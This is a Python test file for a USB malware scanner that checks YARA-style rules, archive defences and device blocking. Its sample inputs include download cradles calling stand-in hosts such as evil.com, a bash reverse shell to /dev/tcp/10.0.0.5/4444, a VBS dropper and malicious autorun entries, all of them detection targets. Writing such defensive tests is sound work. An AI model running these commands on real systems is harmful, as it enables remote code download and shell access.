from pathlib import Path

from usb_analyzer.core.events import DeviceEvent, EventSeverity
from usb_analyzer.policy.enforcement import MockDeviceBlocker
from usb_analyzer.policy.engine import PolicyEngine
from usb_analyzer.policy.models import PolicyMode
from usb_analyzer.policy.store import WhitelistStore
from usb_analyzer.storage_scanner.scanner import scan_path
from usb_analyzer.storage_scanner.service import StorageScanService
from usb_analyzer.storage_scanner.signatures import (
    EICAR_SHA256,
    EICAR_STRING,
    SignatureEngine,
    YaraRule,
)


def test_signature_engine_eicar_hash():
    engine = SignatureEngine()
    threat = engine.check_hash(EICAR_SHA256)
    assert threat is not None
    assert "EICAR" in threat


def test_signature_engine_rules():
    engine = SignatureEngine()

    # 1. EICAR content
    eicar_matches = engine.scan_content(EICAR_STRING)
    rule_names = [m[0] for m in eicar_matches]
    assert "EICAR_Test_File" in rule_names

    # 2. Suspicious autorun
    autorun_content = b"[AutoRun]\r\nopen=setup.exe\r\naction=Run Setup"
    autorun_matches = engine.scan_content(autorun_content, filename="autorun.inf")
    rule_names = [m[0] for m in autorun_matches]
    assert "Suspicious_Autorun_Inf" in rule_names

    # 3. PowerShell download cradle
    ps_content = b"powershell.exe -w hidden (New-Object Net.WebClient).DownloadString('http://evil.com/x')"
    ps_matches = engine.scan_content(ps_content, filename="script.ps1")
    rule_names = [m[0] for m in ps_matches]
    assert "PowerShell_Download_Cradle" in rule_names

    # 4. Clean content
    clean_matches = engine.scan_content(b"Hello world! This is a benign text file.")
    assert len(clean_matches) == 0

    # 5. Encoded PowerShell
    ps_enc = b"powershell.exe -NoProfile -ExecutionPolicy Bypass -enc SQBuAHYAbwBrAGUALQBXAGUAYgBSAGUAcQB1AGUAcwB0AA=="
    enc_matches = engine.scan_content(ps_enc)
    assert any(m[0] == "PowerShell_Encoded_Command" for m in enc_matches)

    # 6. CertUtil download cradle
    certutil_content = b"certutil -urlcache -split -f http://evil.com/payload.exe payload.exe"
    cu_matches = engine.scan_content(certutil_content)
    assert any(m[0] == "CertUtil_Download_Cradle" for m in cu_matches)

    # 7. Double extension masquerade
    de_matches = engine.scan_content(b"dummy", filename="Corporate_Report.pdf.exe")
    assert any(m[0] == "Double_Extension_Masquerade" for m in de_matches)

    # 8. RTLO character spoofing
    rtlo_name = "Invoice_2026\u202Efdp.exe"
    rtlo_matches = engine.scan_content(b"dummy", filename=rtlo_name)
    assert any(m[0] == "RTLO_Character_Spoof" for m in rtlo_matches)


def test_disguised_pe_executable(tmp_path: Path):
    engine = SignatureEngine()
    fake_image = tmp_path / "avatar.jpg"
    # Create valid PE header (MZ at 0, e_lfanew=0x80 at 0x3C, PE\0\0 at 0x80)
    pe_header = b"MZ" + b"\x00" * 58 + b"\x80\x00\x00\x00" + b"\x00" * 64 + b"PE\x00\x00" + b"\x00" * 100
    fake_image.write_bytes(pe_header)

    flags = engine.scan_file(fake_image, sha256="abc123")
    assert "yara:Disguised_PE_Executable" in flags

    # Benign .txt starting with MZ\x00\x00 (without valid PE\0\0 at e_lfanew) must NOT trigger Disguised_PE_Executable.
    benign_txt = tmp_path / "notes.txt"
    benign_txt.write_bytes(b"MZ\x00\x00" + b"A" * 120)
    assert "yara:Disguised_PE_Executable" not in engine.scan_file(benign_txt, sha256="def456")

    # Legitimate .pyd / .node extensions must NOT be flagged as disguised PE executables.
    pyd = tmp_path / "native.pyd"
    pyd.write_bytes(pe_header)
    assert "yara:Disguised_PE_Executable" not in engine.scan_file(pyd, sha256="ghi789")


def test_scenario_2_infected_drive_scan(tmp_path: Path):
    # Scenario 2 from proposal:
    # "Infected drive: EICAR test file plus a fake autorun.inf -> High-severity alert"
    test_root = tmp_path / "usb_drive"
    test_root.mkdir()

    # Create custom test signature engine so Defender on Windows doesn't delete the test file mid-test
    mock_malware_hash = "111122223333444455556666777788889999aaaabbbbccccddddeeeeffff0000"
    engine = SignatureEngine(
        known_hashes={mock_malware_hash: "Test Trojan Payload"},
        custom_rules=[
            YaraRule(
                name="Trojan_Test_Sig",
                description="Simulated malware test signature",
                patterns=[b"MALICIOUS_SIMULATION_STRING_V1"],
            )
        ],
    )

    infected_file = test_root / "suspicious_payload.bin"
    infected_file.write_bytes(b"MALICIOUS_SIMULATION_STRING_V1 extra data")

    autorun_file = test_root / "autorun.inf"
    autorun_file.write_text("[AutoRun]\nopen=suspicious_payload.bin\naction=Open Drive")

    clean_file = test_root / "document.txt"
    clean_file.write_text("Legitimate financial document")

    result = scan_path(test_root, signature_engine=engine)

    assert result.has_threats is True
    assert len(result.files) == 3
    assert len(result.flagged) == 2

    flagged_map = {f.path: f for f in result.flagged}
    assert "suspicious_payload.bin" in flagged_map
    assert "autorun.inf" in flagged_map

    sig_flags = flagged_map["suspicious_payload.bin"].flags
    assert any("Trojan_Test_Sig" in f for f in sig_flags)

    autorun_flags = flagged_map["autorun.inf"].flags
    assert "autorun_inf" in autorun_flags
    assert any("yara:Suspicious_Autorun_Inf" in f for f in autorun_flags)


class FakeEventSink:
    def __init__(self):
        self.events: list[DeviceEvent] = []

    def add(self, event: DeviceEvent) -> DeviceEvent:
        self.events.append(event)
        return event


def test_scenario_2_service_critical_alert_and_block(tmp_path: Path):
    test_root = tmp_path / "infected_usb"
    test_root.mkdir()
    (test_root / "script.ps1").write_text("Invoke-Expression (New-Object Net.WebClient).DownloadString('http://bad.com')")
    (test_root / "autorun.inf").write_text("[autorun]\nshellexecute=payload.bat")

    sink = FakeEventSink()
    store = WhitelistStore(tmp_path / "test.db")
    blocker = MockDeviceBlocker()
    engine = PolicyEngine(store=store, blocker=blocker, mode=PolicyMode.ENFORCE)

    service = StorageScanService(
        event_sink=sink,
        policy_engine=engine,
        max_workers=1,
    )

    device_id = "USBSTOR\\DISK&VEN_INFECTED&PROD_DRIVE\\0014D9999999&0"
    service._scan(device_id, str(test_root))

    event_types = [e.event_type for e in sink.events]
    assert "scan.completed" in event_types
    assert "device.blocked" in event_types

    scan_event = next(e for e in sink.events if e.event_type == "scan.completed")
    assert scan_event.severity == EventSeverity.CRITICAL
    assert scan_event.details["has_threats"] is True
    assert device_id in blocker.blocked_devices


def test_yar_rules_file_loading_and_lnk_reverse_shell_detection(tmp_path: Path) -> None:
    engine = SignatureEngine()
    inventory = engine.get_rule_inventory()
    rule_names = {r["name"] for r in inventory}

    assert {"EICAR_Test_File", "PowerShell_Download_Cradle", "LNK_Embedded_Command_Dropper", "Reverse_Shell_Primitive"}.issubset(rule_names)

    # Simulate malicious Windows .lnk header + UTF-16LE embedded PowerShell payload
    lnk_bytes = b"L\x00\x00\x00\x01\x14\x02\x00" + b"\x00" * 32 + "powershell.exe -w hidden".encode("utf-16-le")
    lnk_matches = [m[0] for m in engine.scan_content(lnk_bytes, filename="Documents.lnk")]
    assert "LNK_Embedded_Command_Dropper" in lnk_matches

    # Reverse shell primitive rule from usb_malware.yar
    revshell_bytes = b"bash -i >& /dev/tcp/10.0.0.5/4444 0>&1"
    rs_matches = [m[0] for m in engine.scan_content(revshell_bytes, filename="run.sh")]
    assert "Reverse_Shell_Primitive" in rs_matches

    # Heuristic keyword indicator flags suspicious doc non-destructively without yara: deletion
    doc = tmp_path / "USB_Malware_Analysis_Notes.txt"
    doc.write_text("Discussion of ransomware and keylogger defense concepts.", encoding="utf-8")
    flags = engine.scan_file(doc, sha256="deadbeef")
    assert "suspicious_keyword_indicator" in flags
    assert not any(f.startswith("yara:") for f in flags)


def test_md5_ioc_file_pe_yar_rules_and_zip_member_inspection(tmp_path: Path) -> None:
    import zipfile

    from usb_analyzer.storage_scanner.signatures import EICAR_MD5

    engine = SignatureEngine()
    # Loaded from malware_hashes.txt
    assert engine.check_hash("unused", md5=EICAR_MD5) is not None
    assert engine.check_hash("ed01ebfbc9eb5bbea545af4d01bf5f1071661840480439c6e5babe8e080e41aa") is not None

    # Compiled PE import & UPX rules: they now require a real PE header (file_is_pe) and API
    # combinations (injection triad / hook + key state + key translation / UPX0+UPX1).
    import struct

    pe = bytearray(1024)
    pe[0:2] = b"MZ"
    struct.pack_into("<I", pe, 0x3C, 0x80)
    pe[0x80:0x84] = b"PE\x00\x00"
    struct.pack_into("<HHIIIHH", pe, 0x84, 0x14C, 3, 1700000000, 0, 0, 0xE0, 0x0102)
    apis = (
        b"VirtualAllocEx\x00WriteProcessMemory\x00CreateRemoteThread\x00SetWindowsHookExW\x00"
        b"GetAsyncKeyState\x00GetKeyNameTextW\x00UPX0\x00UPX1\x00"
    )
    pe_sample = bytes(pe) + apis
    matched_rules = {m[0] for m in engine.scan_content(pe_sample, filename="spy.exe")}
    assert {"Suspicious_PE_Injection_APIs", "Suspicious_PE_Keylogger_APIs", "UPX_Packed_PE_Binary"}.issubset(matched_rules)
    # The same strings without a PE header (e.g. a text file listing API names) match no PE rule
    text_rules = {m[0] for m in engine.scan_content(b"API notes: " + apis, filename="notes.txt")}
    assert not text_rules & {"Suspicious_PE_Injection_APIs", "Suspicious_PE_Keylogger_APIs", "UPX_Packed_PE_Binary"}

    # Zip archive containing a script dropper payload should be scanned safely
    z_path = tmp_path / "bundle.zip"
    with zipfile.ZipFile(z_path, "w") as zf:
        zf.writestr(
            "inner_dropper.vbs",
            'Set h = CreateObject("MSXML2.XMLHTTP"): Set a = CreateObject("ADODB.Stream"): a.SaveToFile "p.exe"',
        )
    z_flags = engine.scan_file(z_path, sha256="0" * 64, md5="0" * 32)
    assert "yara:VBS_WScript_Download_Dropper" in z_flags


def test_yara_x_active_rule_set_version_and_detailed_matches(tmp_path: Path) -> None:
    import ast
    import inspect

    from usb_analyzer.storage_scanner import signatures as sig_mod

    tree = ast.parse(inspect.getsource(sig_mod))
    call_names = {
        node.func.id
        for node in ast.walk(tree)
        if isinstance(node, ast.Call) and isinstance(node.func, ast.Name)
    }
    assert "eval" not in call_names
    assert "exec" not in call_names

    engine = SignatureEngine()
    assert engine.yara_x_active is True
    assert engine._has_native_yara is True
    assert len(engine.rule_set_version) == 64

    # Singleton cache returns identical compiled Rules object on repeat construction
    engine2 = SignatureEngine()
    assert engine2._compiled_rules is engine._compiled_rules
    assert engine2.rule_set_version == engine.rule_set_version

    ps_payload = b"powershell.exe -NoProfile -enc SQBuAHYAbwBrAGUALQBXAGUAYgBSAGUAcQB1AGUAcwB0AA=="
    detailed = engine.scan_content_detailed(ps_payload, filename="payload.ps1")
    assert len(detailed) >= 1
    match = next(m for m in detailed if m["rule"] == "PowerShell_Encoded_Command")
    # C4 match schema; encoded commands are a medium-confidence heuristic (also used by admin tooling)
    assert match["severity"] == "high"
    assert match["confidence"] == "medium"
    assert match["source"] == "yara-x"
    assert match["namespace"] == "usb_malware.yar"
    assert isinstance(match["tags"], list)
    assert "T1027" in match["tactic"]
    assert match["description"]
    assert len(match["matched_patterns"]) >= 1
    first = match["matched_patterns"][0]
    assert first["identifier"] == "$enc"
    assert first["offset"] == 0 and first["length"] > 16


def test_benign_files_with_action_directives_never_match_or_get_deleted(tmp_path: Path) -> None:
    engine = SignatureEngine()

    assert engine.scan_content(b"[settings]\naction = allow\naction = run\n", filename="config.ini") == []
    assert engine.scan_content(b"action=run\naction=allow\nopen=notes.txt\n", filename="README.md") == []
    assert engine.scan_content(b"[AutoRun]\nopen=setup.exe\n", filename="autorun_guide.txt") == []
    assert engine.scan_content(b"[AutoRun]\r\nicon=usb.ico\r\nlabel=WorkDrive\r\n", filename="autorun.inf") == []

    # Verify full scan + service run preserves benign files untouched with SAFE verdict
    usb_dir = tmp_path / "clean_usb"
    usb_dir.mkdir()
    cfg = usb_dir / "config.ini"
    cfg_data = b"[rules]\naction = allow\naction = run\n"
    cfg.write_bytes(cfg_data)
    readme = usb_dir / "README.md"
    readme_data = b"# Usage\nSet action = run in settings.\n"
    readme.write_bytes(readme_data)

    res = scan_path(usb_dir, signature_engine=engine)
    assert res.has_threats is False
    assert res.flagged == []
    assert all(f.classification == "clean" for f in res.files)
    assert res.to_details()["scan_complete"] is True

    sink = FakeEventSink()
    with StorageScanService(sink) as service:
        service.schedule("USBSTOR\\DISK\\BENIGN", str(usb_dir))

    assert cfg.read_bytes() == cfg_data
    assert readme.read_bytes() == readme_data
    completed = next(e for e in sink.events if e.event_type == "scan.completed")
    assert completed.details["verdict"] == "SAFE"
    assert completed.details["deleted_threats"] == []


def test_zip_bomb_nested_depth_member_cap_and_zipslip_defense(tmp_path: Path) -> None:
    import io
    import zipfile

    engine = SignatureEngine()

    # 1. High-ratio ZIP bomb (> 100x compression ratio) must be blocked cleanly
    bomb_path = tmp_path / "bomb.zip"
    with zipfile.ZipFile(bomb_path, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("zeros.txt", b"\x00" * (2 * 1024 * 1024))
    bomb_flags = engine._scan_zip_members(bomb_path)
    assert "zip_bomb_blocked" in bomb_flags

    # 2. Spoofed huge ZipInfo.file_size header (claims 100 MB) must NOT bypass scanning, and budget cap bounds reads
    spoof_big = tmp_path / "spoof_big.zip"
    vbs_payload = b'CreateObject("MSXML2.XMLHTTP"): CreateObject("ADODB.Stream"): s.SaveToFile "x.exe"'
    with zipfile.ZipFile(spoof_big, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("dropper.vbs", vbs_payload)
    patched_big = bytearray(spoof_big.read_bytes()).replace(
        len(vbs_payload).to_bytes(4, "little"),
        (100_000_000).to_bytes(4, "little"),
    )
    spoof_big.write_bytes(patched_big)
    spoof_flags = engine._scan_zip_members(spoof_big)
    assert "yara:VBS_WScript_Download_Dropper" in spoof_flags
    # The spoofed 100 MB declared size is itself reported as decompression-bomb characteristics
    assert "zip_bomb_blocked" in spoof_flags

    budget_zip = tmp_path / "budget_limit.zip"
    with zipfile.ZipFile(budget_zip, "w", compression=zipfile.ZIP_STORED) as zf:
        zf.writestr("large.bin", b"A" * (200 * 1024))
    budget_flags = engine._scan_zip_members(budget_zip, max_total_bytes=64 * 1024)
    assert "archive_limit_exceeded" in budget_flags

    # 3. Nested archive depth limit: 1 nested level scans payload, 2+ nested levels hit archive_limit_exceeded
    inner_buf = io.BytesIO()
    with zipfile.ZipFile(inner_buf, "w") as z_inner:
        z_inner.writestr("dropper.vbs", 'CreateObject("MSXML2.XMLHTTP"): CreateObject("ADODB.Stream"): s.SaveToFile "x"')
    one_deep = tmp_path / "one_deep.zip"
    with zipfile.ZipFile(one_deep, "w") as z_outer:
        z_outer.writestr("nested.zip", inner_buf.getvalue())
    one_deep_flags = engine._scan_zip_members(one_deep, max_depth=2)
    assert "yara:VBS_WScript_Download_Dropper" in one_deep_flags

    lvl2_buf = io.BytesIO()
    with zipfile.ZipFile(lvl2_buf, "w") as z2:
        z2.writestr("inner.zip", inner_buf.getvalue())
    three_deep = tmp_path / "three_deep.zip"
    with zipfile.ZipFile(three_deep, "w") as z_top:
        z_top.writestr("mid.zip", lvl2_buf.getvalue())
    deep_flags = engine._scan_zip_members(three_deep, max_depth=2)
    assert "archive_limit_exceeded" in deep_flags

    # 4. Member count cap (> max_members)
    many_path = tmp_path / "many.zip"
    with zipfile.ZipFile(many_path, "w") as zf:
        for i in range(70):
            zf.writestr(f"f{i}.txt", b"ok")
    many_flags = engine._scan_zip_members(many_path, max_members=64)
    assert "archive_limit_exceeded" in many_flags

    # 5. ZipSlip traversal entry name
    slip_path = tmp_path / "slip.zip"
    with zipfile.ZipFile(slip_path, "w") as zf:
        zf.writestr("../../evil.txt", b"hello")
    slip_flags = engine._scan_zip_members(slip_path)
    assert "zip_slip_path_traversal" in slip_flags
    assert not (tmp_path.parent / "evil.txt").exists()


def test_encrypted_zip_tar_gz_iso_and_reduced_pe_false_positives(tmp_path: Path) -> None:
    import tarfile
    import zipfile

    from usb_analyzer.storage_scanner.analyzer import detect_magic_file_type

    engine = SignatureEngine()

    # 1. Encrypted ZIP member flag (flag_bits |= 0x1) -> unable_to_scan (NOT clean SAFE)
    enc_zip = tmp_path / "secret.zip"
    with zipfile.ZipFile(enc_zip, "w") as zf:
        zf.writestr("locked.txt", b"dummy")
    raw_zip = bytearray(enc_zip.read_bytes())
    # Set bit 0 (encrypted) in local file header & central dir general-purpose bit flag
    pos_lfh = raw_zip.find(b"PK\x03\x04")
    pos_cdh = raw_zip.find(b"PK\x01\x02")
    raw_zip[pos_lfh + 6] |= 0x01
    raw_zip[pos_cdh + 8] |= 0x01
    enc_zip.write_bytes(raw_zip)
    enc_res = scan_path(tmp_path, signature_engine=engine)
    enc_item = next(f for f in enc_res.files if f.path == "secret.zip")
    assert "encrypted_archive_unscannable" in enc_item.flags
    assert enc_item.classification == "unable_to_scan"
    assert enc_item.risk_score >= 25

    # 2. Compressed .tar.gz payload detection
    tar_gz = tmp_path / "bundle.tar.gz"
    inner_ps = tmp_path / "_tmp.ps1"
    inner_ps.write_text("Invoke-Expression (New-Object Net.WebClient).DownloadString('http://evil.invalid')", encoding="utf-8")
    with tarfile.open(tar_gz, "w:gz") as tf:
        tf.add(inner_ps, arcname="dropper.ps1")
    inner_ps.unlink()
    tar_flags = engine.scan_file(tar_gz, sha256="1" * 64)
    assert "yara:PowerShell_Download_Cradle" in tar_flags

    # 3. ISO-9660 'CD001' detected cleanly beyond 8 KiB
    iso_buf = (b"\x00" * 0x8001) + b"CD001" + (b"\x00" * 64)
    assert detect_magic_file_type(iso_buf, ".iso").magic_type == "ISO Disk Image"

    # 4. Bare Windows PE API binary (e.g., signed accessibility tool) is NOT confirmed_malicious
    benign_tool = tmp_path / "SignedHelper.exe"
    benign_tool.write_bytes(b"MZ" + b"\x00" * 60 + b"SetWindowsHookEx\x00GetAsyncKeyState\x00VirtualAlloc\x00WriteProcessMemory")

    # 5. Corrupted/truncated ZIP and .iso disk image fail closed as unable_to_scan (NEVER 0/100 SAFE)
    corrupt_zip = tmp_path / "broken.zip"
    corrupt_zip.write_bytes(b"PK\x03\x04corrupted_payload")
    fake_iso = tmp_path / "payload.iso"
    fake_iso.write_bytes(iso_buf)

    pe_scan = scan_path(tmp_path, signature_engine=engine)
    tool_finding = next(f for f in pe_scan.files if f.path == "SignedHelper.exe")
    assert tool_finding.classification != "confirmed_malicious"

    corrupt_finding = next(f for f in pe_scan.files if f.path == "broken.zip")
    assert corrupt_finding.classification == "unable_to_scan"
    assert corrupt_finding.risk_score >= 20

    # Disk image: raw bytes are scanned but the file system is not enumerated -> explicit coverage
    # gap. ".iso" is also active content, so per C1 precedence the verdict is "untrusted"
    # (ranked above partially_scanned); it is never clean.
    iso_finding = next(f for f in pe_scan.files if f.path == "payload.iso")
    assert "disk_image_not_enumerated" in iso_finding.flags
    assert iso_finding.coverage["complete"] is False
    assert any("not enumerated" in note for note in iso_finding.scan_notes)
    assert iso_finding.classification == "untrusted"
    assert iso_finding.risk_score >= 40
    assert pe_scan.to_details()["scan_complete"] is False
